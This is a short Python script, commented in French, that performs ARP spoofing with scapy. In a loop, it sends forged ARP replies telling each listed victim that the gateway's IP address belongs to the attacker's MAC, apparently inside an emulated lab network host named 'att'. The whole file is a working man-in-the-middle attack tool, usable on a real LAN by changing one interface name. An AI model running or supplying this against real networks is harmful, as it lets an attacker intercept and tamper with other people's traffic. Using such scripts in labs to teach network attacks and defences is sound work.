#!/usr/bin/env python3
"""ARP spoofing : l'attaquant se fait passer pour la passerelle auprès des victimes.

Usage : arp_spoof.py <victime1> <victime2> ... <passerelle>
Lancé dans l'espace réseau de l'hôte 'att'.
"""
import sys
import time

from scapy.all import ARP, send, get_if_hwaddr

INTERVAL = 2  # on ré-empoisonne toutes les 2 s


def main():
    victims = sys.argv[1:-1]
    gateway = sys.argv[-1]
    my_mac = get_if_hwaddr('att-eth0')
    print('Empoisonnement de %s : passerelle %s -> %s' % (victims, gateway, my_mac))
    while True:
        for victim in victims:
            # "La passerelle (gateway), c'est moi (my_mac)" envoyé à la victime
            pkt = ARP(op=2, pdst=victim, psrc=gateway, hwsrc=my_mac)
            send(pkt, verbose=0)
        time.sleep(INTERVAL)


if __name__ == '__main__':
    main()
